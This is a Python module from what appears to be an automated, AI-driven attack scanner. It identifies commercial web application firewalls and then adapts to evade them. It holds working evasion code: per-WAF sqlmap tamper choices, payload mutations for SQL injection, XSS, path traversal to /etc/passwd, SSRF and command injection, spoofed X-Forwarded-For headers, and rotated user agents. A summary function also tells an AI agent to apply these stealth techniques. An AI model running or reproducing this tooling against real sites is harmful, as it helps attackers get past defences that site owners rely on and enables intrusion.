"""
WAF Detection & Adaptive Evasion System.
Detects WAF presence, identifies WAF type, and adjusts scan behavior.
"""
import logging
import re
import time
from dataclasses import dataclass, field
from typing import Optional

logger = logging.getLogger(__name__)


# WAF signature patterns - response headers and body patterns
WAF_SIGNATURES = {
    "cloudflare": {
        "headers": ["cf-ray", "cf-cache-status", "cf-request-id", "__cfduid"],
        "body": ["cloudflare", "attention required", "cf-browser-verification"],
        "codes": [403, 503],
    },
    "akamai": {
        "headers": ["x-akamai-transformed", "akamai-grn", "x-akamai-session-info"],
        "body": ["akamai", "access denied", "reference&#32;&#35;"],
        "codes": [403],
    },
    "aws-waf": {
        "headers": ["x-amzn-requestid", "x-amz-cf-id"],
        "body": ["aws waf", "request blocked", "automated access"],
        "codes": [403],
    },
    "imperva": {
        "headers": ["x-iinfo", "x-cdn"],
        "body": ["incapsula", "imperva", "robot check"],
        "codes": [403],
    },
    "sucuri": {
        "headers": ["x-sucuri-id", "x-sucuri-cache"],
        "body": ["sucuri", "cloudproxy", "access denied - sucuri"],
        "codes": [403],
    },
    "modsecurity": {
        "headers": ["mod_security", "modsecurity"],
        "body": ["mod_security", "modsecurity", "not acceptable", "406 not acceptable"],
        "codes": [403, 406],
    },
    "f5-bigip": {
        "headers": ["x-wa-info", "bigipserver"],
        "body": ["the requested url was rejected", "bigip"],
        "codes": [403],
    },
    "barracuda": {
        "headers": ["barra_counter_session"],
        "body": ["barracuda", "barra_counter_session"],
        "codes": [403],
    },
    "fortiweb": {
        "headers": ["fortiwafsid"],
        "body": ["fortigate", "fortiweb", ".fyi"],
        "codes": [403],
    },
}

# Rate limit indicators
RATE_LIMIT_PATTERNS = [
    r"rate limit",
    r"too many requests",
    r"429",
    r"throttl",
    r"slow down",
    r"try again later",
    r"exceeded.*limit",
]

# Block/challenge indicators
BLOCK_PATTERNS = [
    r"access denied",
    r"403 forbidden",
    r"request blocked",
    r"you (?:have been|are) blocked",
    r"your (?:request|ip)(?:\saddress)? (?:has been|was|is) blocked",
    r"attention required",              # Cloudflare block page
    r"checking your browser",           # Cloudflare JS challenge
    r"\bjust a moment\b",               # Cloudflare interstitial
    r"cf-(?:ray|chl|challenge)",        # Cloudflare markers
    r"captcha",
    r"bots? (?:detected|detection)",
    r"automated (?:traffic|requests?).{0,30}(?:denied|blocked)",
    r"web application firewall",
    r"blocked by .{0,20}(?:waf|firewall|security)",
]


@dataclass
class WAFStatus:
    """Current WAF detection status."""
    detected: bool = False
    waf_name: str = ""
    confidence: float = 0.0
    is_blocking: bool = False
    is_rate_limited: bool = False
    block_count: int = 0
    rate_limit_count: int = 0
    last_block_time: float = 0
    evasion_mode: str = "normal"  # normal, stealth, ultra-stealth
    delay_seconds: float = 1.0
    
    def to_dict(self) -> dict:
        return {
            "detected": self.detected,
            "waf_name": self.waf_name,
            "confidence": self.confidence,
            "is_blocking": self.is_blocking,
            "is_rate_limited": self.is_rate_limited,
            "block_count": self.block_count,
            "rate_limit_count": self.rate_limit_count,
            "evasion_mode": self.evasion_mode,
            "delay_seconds": self.delay_seconds,
        }


class WAFDetector:
    """Detects and adapts to WAF presence."""

    def __init__(self):
        self.status = WAFStatus()
        self._response_history: list[dict] = []  # Track recent responses

    def analyze_response(self, output: str, status_code: int = 200) -> WAFStatus:
        """Analyze a response for WAF/block/rate-limit indicators.
        
        Args:
            output: Raw response text (headers + body)
            status_code: HTTP status code
        """
        output_lower = output.lower()
        
        # 1. Check for WAF signatures
        if not self.status.detected:
            self._detect_waf(output_lower)
        
        # 2. Check for blocking
        is_blocked = self._is_blocked(output_lower, status_code)
        if is_blocked:
            self.status.block_count += 1
            self.status.is_blocking = True
            self.status.last_block_time = time.time()
            self._escalate_evasion()
            logger.warning(f"[WAF] Block detected! Count: {self.status.block_count}, "
                         f"Mode: {self.status.evasion_mode}")
        
        # 3. Check for rate limiting
        is_rate_limited = self._is_rate_limited(output_lower, status_code)
        if is_rate_limited:
            self.status.rate_limit_count += 1
            self.status.is_rate_limited = True
            self._increase_delay()
            logger.warning(f"[WAF] Rate limit detected! Delay: {self.status.delay_seconds}s")
        
        # 4. Track response for pattern analysis
        self._response_history.append({
            "time": time.time(),
            "status": status_code,
            "blocked": is_blocked,
            "rate_limited": is_rate_limited,
            "length": len(output),
        })
        # Keep only last 20 responses
        self._response_history = self._response_history[-20:]
        
        # 5. Auto-recover if no blocks for a while
        if not is_blocked and not is_rate_limited:
            self._try_recover()
        
        return self.status

    def _detect_waf(self, output_lower: str):
        """Identify specific WAF from response."""
        best_match = ""
        best_score = 0
        
        for waf_name, sigs in WAF_SIGNATURES.items():
            score = 0
            # Header matches (weight: 3)
            for header in sigs["headers"]:
                if header in output_lower:
                    score += 3
            # Body matches (weight: 2)
            for pattern in sigs["body"]:
                if pattern in output_lower:
                    score += 2
            
            if score > best_score:
                best_score = score
                best_match = waf_name
        
        if best_score >= 3:
            self.status.detected = True
            self.status.waf_name = best_match
            self.status.confidence = min(1.0, best_score / 10)
            logger.info(f"[WAF] Detected: {best_match} (confidence: {self.status.confidence:.1%})")

    def _is_blocked(self, output_lower: str, status_code: int) -> bool:
        """Check if the response indicates we're being blocked."""
        if status_code in (403, 406, 418):
            return True
        for pattern in BLOCK_PATTERNS:
            if re.search(pattern, output_lower):
                return True
        return False

    def _is_rate_limited(self, output_lower: str, status_code: int) -> bool:
        """Check if we're being rate limited."""
        if status_code == 429:
            return True
        for pattern in RATE_LIMIT_PATTERNS:
            if re.search(pattern, output_lower):
                return True
        return False

    def _escalate_evasion(self):
        """Escalate evasion mode based on block count."""
        if self.status.block_count >= 5:
            self.status.evasion_mode = "ultra-stealth"
            self.status.delay_seconds = max(self.status.delay_seconds, 10.0)
        elif self.status.block_count >= 2:
            self.status.evasion_mode = "stealth"
            self.status.delay_seconds = max(self.status.delay_seconds, 5.0)

    def _increase_delay(self):
        """Exponential backoff on rate limits."""
        self.status.delay_seconds = min(
            30.0,
            self.status.delay_seconds * 1.5
        )

    def _try_recover(self):
        """Gradually reduce evasion after successful responses."""
        # If last 5 responses were clean, try reducing
        recent = self._response_history[-5:]
        if len(recent) >= 5 and all(not r["blocked"] and not r["rate_limited"] for r in recent):
            if self.status.evasion_mode == "ultra-stealth":
                self.status.evasion_mode = "stealth"
                self.status.delay_seconds = max(3.0, self.status.delay_seconds * 0.7)
            elif self.status.evasion_mode == "stealth":
                self.status.evasion_mode = "normal"
                self.status.delay_seconds = max(1.0, self.status.delay_seconds * 0.5)
            self.status.is_blocking = False
            self.status.is_rate_limited = False

    def get_scan_params(self) -> dict:
        """Get recommended scan parameters based on WAF status.
        
        Returns parameters to inject into tool execution.
        """
        params = {
            "delay": self.status.delay_seconds,
            "user_agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
            "threads": 5,
        }
        
        if self.status.evasion_mode == "stealth":
            params.update({
                "threads": 2,
                "user_agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                             "(KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
                "extra_headers": {
                    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                    "Accept-Language": "en-US,en;q=0.5",
                    "Accept-Encoding": "gzip, deflate",
                },
            })
        elif self.status.evasion_mode == "ultra-stealth":
            params.update({
                "threads": 1,
                "user_agent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 "
                             "(KHTML, like Gecko) Version/17.5 Safari/605.1.15",
                "extra_headers": {
                    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                    "Accept-Language": "en-US,en;q=0.9",
                    "Accept-Encoding": "gzip, deflate, br",
                    "Connection": "keep-alive",
                    "Upgrade-Insecure-Requests": "1",
                },
            })
        
        return params

    def get_sqlmap_tamper(self) -> str:
        """Get recommended sqlmap tamper scripts based on WAF type."""
        tampers = {
            "cloudflare": "between,randomcase,space2comment",
            "akamai": "charencode,randomcase,space2plus",
            "aws-waf": "between,randomcase,space2comment,charunicodeencode",
            "imperva": "charencode,charunicodeencode,randomcase,space2plus",
            "modsecurity": "between,randomcase,space2comment,space2hash,modsecurityversioned",
            "f5-bigip": "between,randomcase,space2mysqldash",
            "generic": "between,randomcase,space2comment",
        }
        return tampers.get(self.status.waf_name, tampers["generic"])

    def summary_for_ai(self) -> str:
        """Generate WAF status summary for AI context."""
        if not self.status.detected and self.status.block_count == 0:
            return "WAF: Not detected. Scanning normally."
        
        lines = []
        if self.status.detected:
            lines.append(f"WAF DETECTED: {self.status.waf_name} "
                        f"(confidence: {self.status.confidence:.0%})")
        if self.status.is_blocking:
            lines.append(f"⚠ BLOCKING ACTIVE ({self.status.block_count} blocks)")
        if self.status.is_rate_limited:
            lines.append(f"⚠ RATE LIMITED ({self.status.rate_limit_count} hits)")
        lines.append(f"Evasion mode: {self.status.evasion_mode} | "
                     f"Delay: {self.status.delay_seconds:.1f}s")
        
        if self.status.evasion_mode != "normal":
            lines.append("IMPORTANT: Use stealth techniques:")
            lines.append("  - Add --random-agent to sqlmap")
            lines.append(f"  - Use tamper scripts: {self.get_sqlmap_tamper()}")
            lines.append("  - Avoid aggressive scanning (low threads)")
            lines.append("  - Try URL encoding and case variation in payloads")
        
        return "\n".join(lines)

    # ═══════════════════════════════════════════════════════════════
    # ACTIVE WAF EVASION (H16)
    # ═══════════════════════════════════════════════════════════════

    def get_evasion_curl_flags(self) -> str:
        """Get curl flags that apply active WAF evasion."""
        if self.status.evasion_mode == "normal":
            return ""
        
        params = self.get_scan_params()
        flags = f" -A '{params['user_agent']}'"
        
        extra = params.get("extra_headers", {})
        for k, v in extra.items():
            flags += f" -H '{k}: {v}'"
        
        return flags

    def transform_payload(self, payload: str, attack_type: str = "sqli") -> list[str]:
        """H16: Transform attack payloads to evade WAF filtering.
        
        Returns list of evasion variants.
        """
        variants = [payload]  # Original always included
        
        if self.status.evasion_mode == "normal":
            return variants
        
        if attack_type == "sqli":
            # Case variation
            variants.append(payload.replace("SELECT", "SeLeCt").replace("UNION", "UnIoN"))
            # Comment injection
            variants.append(payload.replace(" ", "/**/"))
            # Double URL encoding
            variants.append(payload.replace("'", "%2527"))
            # Concat bypass
            variants.append(payload.replace("UNION SELECT", "UNION/**/SELECT"))
            # Inline comment between keywords
            variants.append(payload.replace("UNION", "UN/*!*/ION").replace("SELECT", "SE/*!*/LECT"))
            # Tab/newline whitespace substitution
            variants.append(payload.replace(" ", "\t"))
            variants.append(payload.replace(" ", "%0a"))
            if self.status.evasion_mode == "ultra-stealth":
                # Hex encoding
                variants.append(payload.replace("'", "0x27"))
                # Scientific notation for numbers  
                variants.append(payload.replace("1", "1e0"))
                # MySQL version comment bypass
                variants.append(payload.replace("UNION", "/*!50000UNION*/"))
                # Null byte insertion
                variants.append(payload.replace(" ", "%00 "))
        
        elif attack_type == "xss":
            # Case variation
            variants.append(payload.replace("<script>", "<ScRiPt>"))
            # Event handler alternatives
            if "<script>" in payload.lower():
                variants.append('<img src=x onerror=alert(1)>')
                variants.append('<svg/onload=alert(1)>')
                variants.append('<details/open/ontoggle=alert(1)>')
                variants.append('<body/onload=alert(1)>')
            # Double encoding
            variants.append(payload.replace("<", "%253C").replace(">", "%253E"))
            # JavaScript protocol
            variants.append('javascript:alert(1)//')
            if self.status.evasion_mode == "ultra-stealth":
                variants.append('"><img src=x onerror=alert(1)>')
                variants.append('<math><mtext><table><mglyph><svg><mtext><textarea><path id=x d=""><animate attributeName=d dur=1s to="M0 0"/></textarea></mtext></svg></mglyph></table></mtext></math>')
                variants.append("<svg><animate onbegin=alert(1) attributeName=x dur=1s>")
                # Backtick substitution (CloudFlare bypass)
                variants.append(payload.replace("(", "`").replace(")", "`"))
        
        elif attack_type == "lfi":
            # Double encoding
            variants.append(payload.replace("../", "..%252f"))
            # Null byte
            variants.append(payload + "%00")
            # UTF-8 overlong encoding
            variants.append(payload.replace("../", "..%c0%af"))
            # Dot variations
            variants.append(payload.replace("../", "....//"))
            variants.append(payload.replace("../", "..%2f"))
            if self.status.evasion_mode == "ultra-stealth":
                # Path normalization bypass
                variants.append(payload.replace("../", "..\\/"))
                variants.append(payload.replace("/etc/passwd", "/etc/./passwd"))

        elif attack_type == "ssrf":
            # IP obfuscation variants
            variants.append(payload.replace("127.0.0.1", "0x7f000001"))
            variants.append(payload.replace("127.0.0.1", "2130706433"))
            variants.append(payload.replace("127.0.0.1", "0177.0.0.1"))
            variants.append(payload.replace("localhost", "127.0.0.1"))
            if self.status.evasion_mode == "ultra-stealth":
                variants.append(payload.replace("127.0.0.1", "[::1]"))
                variants.append(payload.replace("http://", "http://127.0.0.1@"))

        elif attack_type == "rce":
            # Command separator alternatives
            variants.append(payload.replace(";", "%0a"))
            variants.append(payload.replace(";", "\n"))
            variants.append(payload.replace(" ", "${IFS}"))
            if self.status.evasion_mode == "ultra-stealth":
                variants.append(payload.replace(" ", "$IFS$9"))
                # Wildcard bypass: /etc/passwd → /e??/p???wd
                variants.append(payload.replace("/bin/", "/b?n/"))

        # Deduplicate while preserving order
        seen = set()
        unique = []
        for v in variants:
            if v not in seen:
                seen.add(v)
                unique.append(v)
        return unique

    def get_evasion_headers(self) -> dict[str, str]:
        """Get HTTP headers that help bypass WAF IP-based blocking."""
        if self.status.evasion_mode == "normal":
            return {}
        headers = {
            "X-Originating-IP": "127.0.0.1",
            "X-Forwarded-For": "127.0.0.1",
            "X-Remote-IP": "127.0.0.1",
            "X-Remote-Addr": "127.0.0.1",
        }
        if self.status.evasion_mode == "ultra-stealth":
            headers.update({
                "X-Original-URL": "/",
                "X-Rewrite-URL": "/",
                "X-Custom-IP-Authorization": "127.0.0.1",
                "X-Forwarded-Host": "localhost",
                "Content-Type": "application/x-www-form-urlencoded; charset=ibm500",
            })
        return headers

    def should_retry_with_evasion(self, output: str) -> bool:
        """Check if the output suggests WAF blocking that might benefit from evasion retry."""
        output_lower = output.lower()
        block_indicators = [
            "403 forbidden", "access denied", "blocked",
            "security check", "waf", "firewall",
            "not acceptable", "rate limit",
        ]
        return any(ind in output_lower for ind in block_indicators)
